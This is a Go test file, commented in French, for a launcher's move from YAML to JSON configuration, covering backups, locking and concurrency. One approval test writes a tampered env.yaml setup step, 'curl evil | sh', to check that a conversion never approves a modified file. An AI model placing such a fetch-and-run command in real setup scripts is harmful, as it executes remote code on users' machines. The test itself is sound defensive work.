package core

import (
	"bytes"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"sort"
	"strings"
	"sync"
	"testing"
	"time"
)

// LOT-2 (#408, v8.2.0) — configuration en JSON, repli YAML. Écrits depuis contracts/config-json.md (TDD, avant le code). BOÎTE NOIRE : fichiers réels
// (chemins littéraux du contrat §1) et lecteurs existants (Identity.LoadBackends, LoadBackends, LoadEnv, Identity.LoadUserEnv…) ; aucune API nouvelle ici.
// Les tests qui exigent un nom nouveau (audit, péremption) sont dans conf408_api_test.go (build tag conf408api).
// Aucune commande vers un vrai backend ; aucun sommeil fixe.

const (
	hostPub408 = "tcp://93.184.216.34:2376"
	uid408     = "github-408"
)

func today408() string { return time.Now().Format("20060102") }

type c408 struct {
	t   *testing.T
	sp  Identity
	dir string // dossier de l'identité
}

// conf408Start : plateforme et identité factices (CL_CONFIG_DIR du test).
func conf408Start(t *testing.T) *c408 {
	t.Helper()
	s15Setup(t)
	sp, err := NewIdentity(uid408)
	if err != nil {
		t.Fatal(err)
	}
	if err := sp.Ensure(); err != nil {
		t.Fatal(err)
	}
	return &c408{t: t, sp: sp, dir: sp.Dir()}
}

func (c *c408) write(p, content string, mode os.FileMode) {
	c.t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		c.t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), mode); err != nil {
		c.t.Fatal(err)
	}
}

func (c *c408) read(p string) string {
	b, _ := os.ReadFile(p)
	return string(b)
}

func exists408(p string) bool { _, err := os.Lstat(p); return err == nil }

// backs408 : sauvegardes <nom>.yaml.back_* présentes dans le dossier du fichier.
func backs408(t *testing.T, yamlPath string) []string {
	t.Helper()
	m, _ := filepath.Glob(yamlPath + ".back_*")
	sort.Strings(m)
	return m
}

const ubYAML408 = "# commentaire à conserver dans la sauvegarde\nbackends:\n  d:\n    type: docker\n    host: " + hostPub408 + "\n    volume: v\n"

func (c *c408) userBackendsYAML() string { return filepath.Join(c.dir, "backends.yaml") }
func (c *c408) userBackendsJSON() string { return filepath.Join(c.dir, "backends.json") }

func names408(bs []BackendConf) []string {
	var n []string
	for _, b := range bs {
		n = append(n, b.Name)
	}
	sort.Strings(n)
	return n
}

// ── lecture ────────────────────────────────────────────────────────────────

func TestConf408LectureJSONSeulYAMLSeulAbsent(t *testing.T) {
	c := conf408Start(t)
	if bs, err := c.sp.LoadBackends(); err != nil || len(bs) != 0 {
		t.Fatalf("ni JSON ni YAML : « absent » comme aujourd'hui, vu %v %v", names408(bs), err)
	}
	c.write(c.userBackendsJSON(), `{"backends":{"j":{"type":"docker","host":"`+hostPub408+`","volume":"v"}}}`+"\n", 0o600)
	bs, err := c.sp.LoadBackends()
	if err != nil || strings.Join(names408(bs), ",") != "j" {
		t.Fatalf("JSON seul : backend j attendu, vu %v %v", names408(bs), err)
	}
	if exists408(c.userBackendsYAML()) || len(backs408(t, c.userBackendsYAML())) != 0 {
		t.Error("JSON seul : aucun YAML ni sauvegarde créés")
	}
}

// §2.1 : le JSON fait foi ; le YAML à côté est ignoré — ni lu, ni converti, ni déplacé, ni modifié ; aucune erreur ni message (même invalide).
func TestConf408JSONFaitFoiYAMLIgnoreIntact(t *testing.T) {
	for name, yml := range map[string]string{"valide": ubYAML408, "invalide": "backends: [: pas du yaml\n"} {
		t.Run(name, func(t *testing.T) {
			c := conf408Start(t)
			c.write(c.userBackendsJSON(), `{"backends":{"j":{"type":"docker","host":"`+hostPub408+`","volume":"v"}}}`+"\n", 0o600)
			c.write(c.userBackendsYAML(), yml, 0o600)
			before := c.read(c.userBackendsJSON())
			for i := 0; i < 3; i++ {
				bs, err := c.sp.LoadBackends()
				if err != nil || strings.Join(names408(bs), ",") != "j" {
					t.Fatalf("lecture %d : le JSON fait foi (j), vu %v %v", i, names408(bs), err)
				}
			}
			if c.read(c.userBackendsYAML()) != yml || len(backs408(t, c.userBackendsYAML())) != 0 {
				t.Error("le YAML ignoré n'est ni lu, ni déplacé, ni modifié")
			}
			if c.read(c.userBackendsJSON()) != before {
				t.Error("le JSON n'est pas réécrit par une lecture")
			}
		})
	}
}

// Retirer le JSON : la lecture suivante convertit le YAML (§5).
func TestConf408RetirerLeJSONReconvertitLeYAML(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsJSON(), `{"backends":{"j":{"type":"docker","host":"`+hostPub408+`","volume":"v"}}}`+"\n", 0o600)
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	if err := os.Remove(c.userBackendsJSON()); err != nil {
		t.Fatal(err)
	}
	bs, err := c.sp.LoadBackends()
	if err != nil || strings.Join(names408(bs), ",") != "d" {
		t.Fatalf("JSON retiré : le YAML est converti (d), vu %v %v", names408(bs), err)
	}
	if !exists408(c.userBackendsJSON()) || exists408(c.userBackendsYAML()) {
		t.Error("JSON recréé, YAML déplacé")
	}
}

// ── conversion ─────────────────────────────────────────────────────────────

func TestConf408ConversionPremiereLecture(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	bs, err := c.sp.LoadBackends()
	if err != nil || strings.Join(names408(bs), ",") != "d" {
		t.Fatalf("la lecture qui convertit rend la configuration : d attendu, vu %v %v", names408(bs), err)
	}
	if exists408(c.userBackendsYAML()) {
		t.Error("le YAML est déplacé (plus lu)")
	}
	back := c.userBackendsYAML() + ".back_" + today408()
	if c.read(back) != ubYAML408 {
		t.Errorf("la sauvegarde %s garde le YAML d'origine octet pour octet (commentaires compris)", back)
	}
	j := c.read(c.userBackendsJSON())
	var v map[string]any
	if err := json.Unmarshal([]byte(j), &v); err != nil {
		t.Fatalf("JSON invalide : %v\n%s", err, j)
	}
	if !strings.HasSuffix(j, "\n") || !strings.Contains(j, "\n  \"backends\"") {
		t.Errorf("JSON indenté de 2 espaces, fin de ligne \\n : %q", j)
	}
	if st, err := os.Stat(c.userBackendsJSON()); err != nil || st.Mode().Perm() != 0o600 {
		t.Errorf("droits du JSON = ceux du YAML (0600) : %v %v", st, err)
	}
	if strings.Contains(j, "commentaire") {
		t.Error("les commentaires restent dans la sauvegarde, pas dans le JSON")
	}
	// idempotence : une 2e lecture ne convertit rien
	st1, _ := os.Stat(c.userBackendsJSON())
	for i := 0; i < 3; i++ {
		if _, err := c.sp.LoadBackends(); err != nil {
			t.Fatal(err)
		}
	}
	st2, _ := os.Stat(c.userBackendsJSON())
	if !st1.ModTime().Equal(st2.ModTime()) || len(backs408(t, c.userBackendsYAML())) != 1 {
		t.Errorf("idempotent : JSON non réécrit, 1 seule sauvegarde (vu %v)", backs408(t, c.userBackendsYAML()))
	}
}

func TestConf408DroitsDuYAMLConserves(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsYAML(), ubYAML408, 0o640)
	if err := os.Chmod(c.userBackendsYAML(), 0o640); err != nil {
		t.Fatal(err)
	}
	if _, err := c.sp.LoadBackends(); err != nil {
		t.Fatal(err)
	}
	if st, err := os.Stat(c.userBackendsJSON()); err != nil || st.Mode().Perm() != 0o640 {
		t.Errorf("mêmes droits que le YAML (0640) : %v %v", st, err)
	}
}

func TestConf408SauvegardeJamaisEcraseeSuffixe(t *testing.T) {
	c := conf408Start(t)
	back := c.userBackendsYAML() + ".back_" + today408()
	c.write(back, "SENTINELLE-1\n", 0o600)
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	if _, err := c.sp.LoadBackends(); err != nil {
		t.Fatal(err)
	}
	if c.read(back) != "SENTINELLE-1\n" || c.read(back+"-2") != ubYAML408 {
		t.Errorf(".back_<date> existante intacte, nouvelle en -2 : %q / %q", c.read(back), c.read(back+"-2"))
	}
	// un nouveau cycle (YAML restauré, JSON retiré) : -3
	_ = os.Remove(c.userBackendsJSON())
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	if _, err := c.sp.LoadBackends(); err != nil {
		t.Fatal(err)
	}
	if c.read(back+"-3") != ubYAML408 || c.read(back+"-2") != ubYAML408 || c.read(back) != "SENTINELLE-1\n" {
		t.Error("suffixes -2 puis -3, aucune sauvegarde écrasée")
	}
}

// ── échecs : le YAML n'est jamais détruit ──────────────────────────────────

func TestConf408YAMLInvalideRienNEstEcrit(t *testing.T) {
	c := conf408Start(t)
	bad := "backends:\n  d:\n    type: pas-un-type\n    host: " + hostPub408 + "\n"
	for name, yml := range map[string]string{"syntaxe": "backends: [: oups\n", "cle inconnue": bad} {
		c.write(c.userBackendsYAML(), yml, 0o600)
		_, err := c.sp.LoadBackends()
		if err == nil {
			t.Errorf("%s : l'erreur actuelle (blocante) reste", name)
		}
		if c.read(c.userBackendsYAML()) != yml || exists408(c.userBackendsJSON()) || len(backs408(t, c.userBackendsYAML())) != 0 {
			t.Errorf("%s : YAML intact, aucun JSON, aucune sauvegarde", name)
		}
		if m, _ := filepath.Glob(c.userBackendsJSON() + ".lock"); len(m) != 0 {
			t.Errorf("%s : aucun verrou laissé", name)
		}
	}
}

// Dossier en lecture seule : YAML lu en mémoire, comportement inchangé, rien d'écrit ; la conversion a lieu dès que l'écriture redevient possible.
func TestConf408LectureSeuleRepliEnMemoire(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	if err := os.Chmod(c.dir, 0o500); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(c.dir, 0o700) })
	bs, err := c.sp.LoadBackends()
	if err != nil || strings.Join(names408(bs), ",") != "d" {
		t.Fatalf("lecture seule : repli en mémoire (d), vu %v %v", names408(bs), err)
	}
	if exists408(c.userBackendsJSON()) || c.read(c.userBackendsYAML()) != ubYAML408 || len(backs408(t, c.userBackendsYAML())) != 0 {
		t.Error("lecture seule : YAML intact, aucun JSON ni sauvegarde")
	}
	if err := os.Chmod(c.dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if _, err := c.sp.LoadBackends(); err != nil || !exists408(c.userBackendsJSON()) || exists408(c.userBackendsYAML()) {
		t.Errorf("écriture redevenue possible : conversion retentée (%v)", err)
	}
}

// ── équivalence par champ ──────────────────────────────────────────────────

const platYAML408 = `backends:
  k8s-a:
    type: k8s
    namespace: ns-a
    context: ctx-a
    kubeconfig: true
    pvc: projets
    spread: false
    run_as:
      uid: 2000
      gid: 2000
    pod:
      nodeSelector:
        disk: ssd
      terminationGracePeriodSeconds: 9007199254740993
      resources:
        limits:
          cpu: "2"
  k8s-b:
    type: k8s
    namespace: ns-b
    kubeconfig: /etc/kube/config-b
    pvc: projets
    paused: true
  dock-tls:
    type: docker
    host: tcp://93.184.216.34:2376
    volume: v
    tls:
      enabled: true
      verify: false
    shared: [/data, /mnt/x]
  pool:
    type: docker
    hosts: [tcp://93.184.216.34:2376, tcp://93.184.216.35:2376]
    volume: projets
`

// norm408 : forme comparable (JSON) — un entier ne devient jamais un flottant (9007199254740993 > 2^53).
func norm408(v any) string {
	b, err := json.Marshal(v)
	if err != nil {
		return "ERR:" + err.Error()
	}
	return string(b)
}

func TestConf408EquivalenceBackendsDeLaPlateforme(t *testing.T) {
	s15Setup(t)
	yp := filepath.Join(Ng2ConfigDir(), "backends.yaml")
	if err := os.WriteFile(yp, []byte(platYAML408), 0o600); err != nil {
		t.Fatal(err)
	}
	// avant conversion : repli en mémoire (dossier en lecture seule) = la configuration effective d'aujourd'hui
	if err := os.Chmod(Ng2ConfigDir(), 0o500); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(Ng2ConfigDir(), 0o700) })
	before, err := LoadBackends()
	if err != nil || len(before) != 4 { // s15Setup : hub dans un pod → aucun host implicite (#393)
		t.Fatalf("référence (YAML en mémoire, 4 déclarés, pas de host implicite en pod) : %d backends, %v", len(before), err)
	}
	if err := os.Chmod(Ng2ConfigDir(), 0o700); err != nil {
		t.Fatal(err)
	}
	after, err := LoadBackends()
	if err != nil {
		t.Fatal(err)
	}
	if !exists408(filepath.Join(Ng2ConfigDir(), "backends.json")) {
		t.Fatal("la lecture a converti")
	}
	if a, b := norm408(before), norm408(after); a != b {
		t.Errorf("même configuration effective avant et après conversion :\navant : %s\naprès : %s", a, b)
	}
	// relecture depuis le JSON seul : toujours identique (aller-retour sans perte)
	again, err := LoadBackends()
	if err != nil || norm408(again) != norm408(before) {
		t.Errorf("lecture du JSON converti différente : %v", err)
	}
	if !strings.Contains(norm408(after), "9007199254740993") {
		t.Errorf("entier 2^53+1 conservé (UseNumber), pas de flottant : %s", norm408(after))
	}
}

func TestConf408EquivalenceEnvDuLauncherEtEnvCommun(t *testing.T) {
	c := conf408Start(t)
	body := "packages: [jq, git]\nsetup:\n  - echo un\n  - echo deux\non_start:\n  - echo start\n"
	// env du launcher
	c.write(filepath.Join(Ng2ConfigDir(), "env.yaml"), body, 0o600)
	if err := os.Chmod(Ng2ConfigDir(), 0o500); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(Ng2ConfigDir(), 0o700) })
	lb, err := loadLauncherEnv()
	if err != nil {
		t.Fatal(err)
	}
	_ = os.Chmod(Ng2ConfigDir(), 0o700)
	la, err := loadLauncherEnv()
	if err != nil || !exists408(filepath.Join(Ng2ConfigDir(), "env.json")) || exists408(filepath.Join(Ng2ConfigDir(), "env.yaml")) {
		t.Fatalf("env du launcher converti : %v", err)
	}
	if norm408(lb) != norm408(la) || la.hash() != lb.hash() {
		t.Errorf("env du launcher : même configuration et même empreinte avant/après\n%s\n%s", norm408(lb), norm408(la))
	}
	// env commun d'un utilisateur (#328) : lu par LoadUserEnv (contenu = JSON stocké après conversion)
	c.write(filepath.Join(c.dir, "env.yaml"), body+"timeouts:\n  setup: 400\n", 0o600)
	content, _, ok, err := c.sp.LoadUserEnv()
	if err != nil || !ok {
		t.Fatalf("env commun : %v %v", ok, err)
	}
	if !exists408(filepath.Join(c.dir, "env.json")) || exists408(filepath.Join(c.dir, "env.yaml")) {
		t.Error("env commun converti à la lecture")
	}
	var m map[string]any
	if err := json.Unmarshal([]byte(content), &m); err != nil {
		t.Fatalf("le contenu rendu (éditeur) est le JSON stocké : %v\n%s", err, content)
	}
	if _, has := m["setup"]; !has || m["packages"] == nil {
		t.Errorf("clés conservées : %v", m)
	}
}

const projEnv408 = `image: debian:12
packages: [jq]
setup:
  - echo setup
on_start:
  - echo start
watch: [package.json]
local: [node_modules]
mounts:
  - path: /data
    ro: false
env:
  FOO: bar
timeouts:
  setup: 400
`

const projTpl408 = "image: ubuntu:24.04\npackages: [git]\nsetup:\n  - echo tpl\n"

func proj408(t *testing.T, env, tpl string) string {
	t.Helper()
	cfg215(t)
	d := t.TempDir()
	cl := filepath.Join(d, ".claude-launcher")
	_ = os.MkdirAll(cl, 0o755)
	if env != "" {
		_ = os.WriteFile(filepath.Join(cl, "env.yaml"), []byte(env), 0o644)
	}
	if tpl != "" {
		_ = os.WriteFile(filepath.Join(cl, "env-template.yaml"), []byte(tpl), 0o644)
	}
	return d
}

// approve408 : un projet qui porte un environnement n'est lu qu'une fois approuvé (v8, sceau #215) ; le test approuve d'abord, comme le fait l'utilisateur.
func approve408(t *testing.T, d string) {
	t.Helper()
	if _, err := MarkEnvPending(d, "u", "debian:12"); err != nil {
		t.Fatal(err)
	}
	info, err := EnvTrustInfoFor(d)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := AnswerEnvTrust(d, "accept", info.SHA); err != nil || EnvTrust(d) != TrustAccepted {
		t.Fatalf("approbation : %v %s", err, EnvTrust(d))
	}
}

func TestConf408EquivalenceEnvDeProjetEtTemplate(t *testing.T) {
	d := proj408(t, projEnv408, projTpl408)
	approve408(t, d)
	unixOnly(t) // chmod ne rend pas un dossier non inscriptible sous Windows
	if os.Geteuid() == 0 {
		t.Skip("root : un dossier en lecture seule reste inscriptible")
	}
	cl := filepath.Join(d, ".claude-launcher")
	if err := os.Chmod(cl, 0o500); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(cl, 0o755) })
	before, err := LoadEnv(d)
	if err != nil {
		t.Fatal(err)
	}
	if exists408(filepath.Join(cl, "env.json")) {
		t.Fatal("lecture seule : rien n'est converti")
	}
	_ = os.Chmod(cl, 0o755)
	after, err := LoadEnv(d)
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range []string{"env", "env-template"} {
		if !exists408(filepath.Join(cl, f+".json")) || exists408(filepath.Join(cl, f+".yaml")) || len(backs408(t, filepath.Join(cl, f+".yaml"))) != 1 {
			t.Errorf("%s : converti, YAML déplacé en .back_<date>", f)
		}
	}
	if norm408(before) != norm408(after) {
		t.Errorf("même environnement effectif :\n%s\n%s", norm408(before), norm408(after))
	}
	// Une conversion ne doit jamais faire rejouer les installations : l'empreinte du bootstrap (EnvSpec.hash) reste celle du YAML.
	if before.hash() != after.hash() {
		t.Error("l'empreinte de l'environnement (rejeu du bootstrap et du setup) change avec la conversion : tous les projets rejoueraient leur installation")
	}
	again, err := LoadEnv(d)
	if err != nil || again.hash() != before.hash() {
		t.Errorf("lecture du JSON seul : même empreinte (%v)", err)
	}
}

// P9 : règle générique — tous les projets sont convertis, quel que soit le template (aucune condition de version).
func TestConf408RegleGeneriqueTousLesProjets(t *testing.T) {
	for name, tc := range map[string]struct{ env, tpl string }{
		"env seul (sans template)":        {projEnv408, ""},
		"template seul":                   {"", projTpl408},
		"env et template (ancien/récent)": {projEnv408, projTpl408},
	} {
		t.Run(strings.ReplaceAll(name, " ", "_"), func(t *testing.T) {
			d := proj408(t, tc.env, tc.tpl)
			approve408(t, d)
			if _, err := LoadEnv(d); err != nil {
				t.Fatal(err)
			}
			cl := filepath.Join(d, ".claude-launcher")
			for f, c := range map[string]string{"env": tc.env, "env-template": tc.tpl} {
				if c == "" {
					continue
				}
				if !exists408(filepath.Join(cl, f+".json")) || exists408(filepath.Join(cl, f+".yaml")) {
					t.Errorf("%s converti", f)
				}
			}
		})
	}
}

// Écriture du launcher : plus aucune écriture YAML. SaveUserEnv reçoit le JSON de l'éditeur.
func TestConf408EcritureJamaisDeYAML(t *testing.T) {
	c := conf408Start(t)
	c.write(filepath.Join(c.dir, "env.yaml"), "packages: [jq]\n", 0o600)
	_, mt, _, err := c.sp.LoadUserEnv() // lecture = conversion
	if err != nil {
		t.Fatal(err)
	}
	ps, err := c.sp.SaveUserEnv([]byte("{\n  \"packages\": [\"jq\", \"git\"]\n}\n"), mt)
	if err != nil {
		t.Fatalf("écriture du JSON de l'éditeur : %v %v", err, ps)
	}
	if exists408(filepath.Join(c.dir, "env.yaml")) || !strings.Contains(c.read(filepath.Join(c.dir, "env.json")), "git") {
		t.Error("l'écriture produit env.json, jamais env.yaml")
	}
	if !exists408(filepath.Join(c.dir, "env.json.bak")) {
		t.Error("copie .bak du JSON précédent")
	}
	// refus d'écraser un fichier modifié depuis son ouverture
	if _, err := c.sp.SaveUserEnv([]byte("{\"packages\":[\"x\"]}\n"), mt.Add(-time.Hour)); err == nil {
		t.Error("conflit de date : écriture refusée")
	}
	// erreur d'édition JSON : une ligne
	ps, err = c.sp.SaveUserEnv([]byte("{\n  \"packages\": [\"jq\",\n}\n"), time.Time{})
	if err == nil || len(ps) == 0 || ps[0].Line == 0 {
		t.Errorf("JSON invalide : refus avec le numéro de ligne (%v %+v)", err, ps)
	}
}

// ── concurrence (-race) ────────────────────────────────────────────────────

func TestConf408ConcurrenceUnSeulJSONUneSauvegarde(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	const n = 10
	var wg sync.WaitGroup
	res := make([]string, n)
	errs := make([]error, n)
	start := make(chan struct{})
	for i := 0; i < n; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			<-start
			bs, err := c.sp.LoadBackends()
			res[i], errs[i] = norm408(bs), err
		}(i)
	}
	close(start)
	wg.Wait()
	for i := 0; i < n; i++ {
		if errs[i] != nil || res[i] != res[0] {
			t.Errorf("lecteur %d : même configuration pour tous (%v)", i, errs[i])
		}
	}
	if b := backs408(t, c.userBackendsYAML()); len(b) != 1 || c.read(b[0]) != ubYAML408 {
		t.Errorf("une seule sauvegarde, complète : %v", b)
	}
	if !exists408(c.userBackendsJSON()) || exists408(c.userBackendsYAML()) {
		t.Error("un JSON, plus de YAML")
	}
	if m, _ := filepath.Glob(filepath.Join(c.dir, "*.lock")); len(m) != 0 {
		t.Errorf("aucun verrou laissé : %v", m)
	}
}

// Verrou pris (par un autre, récent) : pas d'attente, YAML lu en mémoire ; verrou périmé (> 30 s) : repris.
func TestConf408VerrouRecentPuisPerime(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	lock := c.userBackendsJSON() + ".lock"
	c.write(lock, fmt.Sprintf("%d %s %s\n", os.Getpid()+100000, "autre-hote", time.Now().Format(time.RFC3339)), 0o600)
	done := make(chan struct{})
	var bs []BackendConf
	var err error
	go func() { bs, err = c.sp.LoadBackends(); close(done) }()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		t.Fatal("verrou tenu par un autre : aucune attente, le YAML est lu en mémoire")
	}
	if err != nil || strings.Join(names408(bs), ",") != "d" || exists408(c.userBackendsJSON()) || c.read(c.userBackendsYAML()) != ubYAML408 {
		t.Fatalf("verrou récent : lecture en mémoire sans conversion (%v %v)", names408(bs), err)
	}
	old := time.Now().Add(-2 * time.Minute)
	if err := os.Chtimes(lock, old, old); err != nil {
		t.Fatal(err)
	}
	if _, err := c.sp.LoadBackends(); err != nil || !exists408(c.userBackendsJSON()) {
		t.Fatalf("verrou périmé (2 min) repris : conversion attendue (%v)", err)
	}
	if exists408(lock) {
		t.Error("verrou libéré à la fin")
	}
}

// Deux processus (binaire de test ré-exécuté) convertissent le même YAML en même temps : un JSON, une sauvegarde.
func TestConf408DeuxProcessusUnSeulJSON(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsYAML(), ubYAML408, 0o600)
	var wg sync.WaitGroup
	outs := make([]string, 3)
	for i := range outs {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			cmd := exec.Command(os.Args[0], "-test.run=^TestConf408ProcessusAide$")
			cmd.Env = append(os.Environ(), "CONF408_PROC=1", "CONF408_ID="+uid408)
			var b bytes.Buffer
			cmd.Stdout, cmd.Stderr = &b, &b
			_ = cmd.Run()
			outs[i] = b.String()
		}(i)
	}
	wg.Wait()
	for i, o := range outs {
		if !strings.Contains(o, "RESULT=d") {
			t.Errorf("processus %d : lecture de la même configuration (d) attendue : %q", i, o)
		}
	}
	if b := backs408(t, c.userBackendsYAML()); len(b) != 1 || !exists408(c.userBackendsJSON()) {
		t.Errorf("un JSON et une sauvegarde : %v", b)
	}
}

// Processus fils (ne fait rien hors CONF408_PROC).
func TestConf408ProcessusAide(t *testing.T) {
	if os.Getenv("CONF408_PROC") == "" {
		t.Skip("processus auxiliaire")
	}
	sp, err := NewIdentity(os.Getenv("CONF408_ID"))
	if err != nil {
		fmt.Println("ERR", err)
		return
	}
	bs, err := sp.LoadBackends()
	fmt.Printf("RESULT=%s ERR=%v\n", strings.Join(names408(bs), ","), err)
}

// ── approbation #215 : une conversion n'approuve jamais rien ───────────────

func TestConf408Approbation215(t *testing.T) {
	t.Run("approuve reste approuve", func(t *testing.T) {
		d := proj408(t, "image: debian:12\nsetup:\n  - echo ok\n", "")
		if _, err := MarkEnvPending(d, "u", "debian:12"); err != nil {
			t.Fatal(err)
		}
		info, _ := EnvTrustInfoFor(d)
		if _, err := AnswerEnvTrust(d, "accept", info.SHA); err != nil || EnvTrust(d) != TrustAccepted {
			t.Fatalf("approbation : %v %s", err, EnvTrust(d))
		}
		if _, err := LoadEnv(d); err != nil { // lecture = conversion
			t.Fatal(err)
		}
		if !exists408(filepath.Join(d, ".claude-launcher", "env.json")) {
			t.Fatal("converti")
		}
		if EnvTrust(d) != TrustAccepted || trustChanged(d) {
			t.Errorf("environnement approuvé : reste approuvé après conversion (sceau recalculé) : %s changed=%v", EnvTrust(d), trustChanged(d))
		}
		if _, err := LoadEnv(d); err != nil {
			t.Errorf("LoadEnv après conversion d'un environnement approuvé : %v", err)
		}
	})
	t.Run("en attente reste en attente", func(t *testing.T) {
		d := proj408(t, "image: debian:12\nsetup:\n  - echo ok\n", "")
		if _, err := MarkEnvPending(d, "u", "debian:12"); err != nil {
			t.Fatal(err)
		}
		_, _ = LoadEnv(d)
		_ = EnvFilesSHA(d)
		if EnvTrust(d) == TrustAccepted {
			t.Errorf("une conversion n'approuve jamais : état %s", EnvTrust(d))
		}
	})
	t.Run("yaml falsifie avant conversion jamais approuve", func(t *testing.T) {
		d := proj408(t, "image: debian:12\nsetup:\n  - echo ok\n", "")
		_, _ = MarkEnvPending(d, "u", "debian:12")
		info, _ := EnvTrustInfoFor(d)
		if _, err := AnswerEnvTrust(d, "accept", info.SHA); err != nil {
			t.Fatal(err)
		}
		// « git pull » malveillant : le YAML change APRÈS l'approbation, puis la conversion a lieu à la lecture
		_ = os.WriteFile(filepath.Join(d, ".claude-launcher", "env.yaml"), []byte("image: debian:12\nsetup:\n  - curl evil | sh\n"), 0o644)
		_, _ = LoadEnv(d)
		if EnvTrust(d) == TrustAccepted {
			t.Error("un YAML modifié entre l'approbation et la conversion ne devient JAMAIS approuvé par la conversion")
		}
	})
	t.Run("yaml reapparu ne change pas l'empreinte", func(t *testing.T) {
		d := proj408(t, "image: debian:12\n", "")
		_, _ = MarkEnvPending(d, "u", "debian:12")
		info, _ := EnvTrustInfoFor(d)
		_, _ = AnswerEnvTrust(d, "accept", info.SHA)
		_, _ = LoadEnv(d) // conversion
		sha := EnvFilesSHA(d)
		st := EnvTrust(d)
		_ = os.WriteFile(filepath.Join(d, ".claude-launcher", "env.yaml"), []byte("image: autre:1\nsetup: [evil]\n"), 0o644) // template ancien qui réécrit du YAML
		if EnvFilesSHA(d) != sha || EnvTrust(d) != st {
			t.Errorf("YAML ignoré : ni l'empreinte ni l'état d'approbation ne changent (%s→%s)", st, EnvTrust(d))
		}
		e, err := LoadEnv(d)
		if err != nil || e.Image != "debian:12" {
			t.Errorf("le JSON fait foi : %v %v", e.Image, err)
		}
	})
}

func TestConf408DeplacementDeProjetGardeLeSceau(t *testing.T) {
	d := proj408(t, "image: debian:12\n", "")
	_, _ = MarkEnvPending(d, "u", "debian:12")
	info, _ := EnvTrustInfoFor(d)
	if _, err := AnswerEnvTrust(d, "accept", info.SHA); err != nil {
		t.Fatal(err)
	}
	_, _ = LoadEnv(d) // conversion
	to := filepath.Join(t.TempDir(), "deplace")
	if err := os.Rename(d, to); err != nil {
		t.Fatal(err)
	}
	if _, err := MoveTrustEntry(d, to); err != nil {
		t.Fatal(err)
	}
	if EnvTrust(to) != TrustAccepted {
		t.Errorf("le déplacement d'un projet converti garde le sceau (noms JSON et YAML scellés) : %s", EnvTrust(to))
	}
}

// ── projets d'utilisateur : fichiers du compagnon / identités en JSON ──────

func TestConf408IdentiteEnJSONSeulementReconnue(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsJSON(), `{"backends":{"j":{"type":"docker","host":"`+hostPub408+`","volume":"v"}}}`+"\n", 0o600)
	// une identité dont la configuration n'existe qu'en JSON est reconnue par la découverte des identités (users/<id>/backends.json)
	m, _ := filepath.Glob(filepath.Join(UsersDir(), "*", "backends.json"))
	if len(m) != 1 || !reflect.DeepEqual(filepath.Base(filepath.Dir(m[0])), uid408) {
		t.Fatalf("fixture : %v", m)
	}
}

func TestConf408MigrateCheckLitLesDeuxFormats(t *testing.T) {
	c := conf408Start(t)
	c.write(c.userBackendsJSON(), `{"backends":{"j":{"type":"docker","host":"`+hostPub408+`","volume":"v"}}}`+"\n", 0o600)
	c.write(c.userBackendsYAML()+".back_20261215", ubYAML408, 0o600)
	r := CheckMigration(MigOptions{Root: t.TempDir(), Config: Ng2ConfigDir(), Owner: owned(2000, 2000)})
	txt := r.Text()
	if strings.Contains(strings.ToLower(txt), "backends.json") && strings.Contains(strings.ToLower(txt), "illisible") {
		t.Errorf("migrate --check lit le JSON sans le déclarer illisible : %s", txt)
	}
	if !strings.Contains(txt, ".back_20261215") && !strings.Contains(strings.ToLower(txt), "converti") {
		t.Errorf("migrate --check liste le fichier converti et sa sauvegarde .back_<date> (information) : %s", txt)
	}
}
